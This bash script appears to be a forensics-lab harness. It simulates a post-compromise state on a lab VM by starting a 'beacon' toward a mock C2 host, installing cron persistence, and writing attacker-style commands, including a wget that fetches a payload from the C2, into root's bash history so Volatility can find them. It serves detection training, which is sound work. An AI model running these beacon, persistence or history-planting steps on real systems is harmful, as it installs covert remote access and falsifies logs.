#!/usr/bin/env bash
# Controlled-scenario "compromise" harness — BENIGN.
#
# Run this INSIDE the victim OCI machine after the vulnerable app is up. It
# simulates the post-exploitation state deterministically (no exploit payload,
# no real malware): it drops the benign beacon, installs the benign cron
# fixture, starts the beacon toward the mock C2, and writes the commands into
# bash history so Volatility 3 linux.bash has ground truth to find.
set -euo pipefail

C2_HOST="${C2_HOST:-10.64.0.50}"
C2_PORT="${C2_PORT:-4444}"

echo "[harness] dropping benign beacon and persistence fixture"
bash /tmp/persistence.sh

echo "[harness] recording attacker-style shell history (ground truth for linux.bash)"
cat >> /root/.bash_history <<EOF
wget -qO /tmp/beacon http://${C2_HOST}:${C2_PORT}/beacon
bash /tmp/persistence.sh
/opt/beacon/beacon --host ${C2_HOST} --port ${C2_PORT} --attempts 3 --log /var/log/twin-beacon.log
cat /etc/cron.d/twin-beacon
EOF

echo "[harness] starting benign beacon toward mock C2 ${C2_HOST}:${C2_PORT}"
nohup /opt/beacon/beacon --host "$C2_HOST" --port "$C2_PORT" --attempts 3 --delay 2 \
  --log /var/log/twin-beacon.log >/dev/null 2>&1 &

sleep 1
echo "[harness] scenario state installed (benign; controlled lab only)"
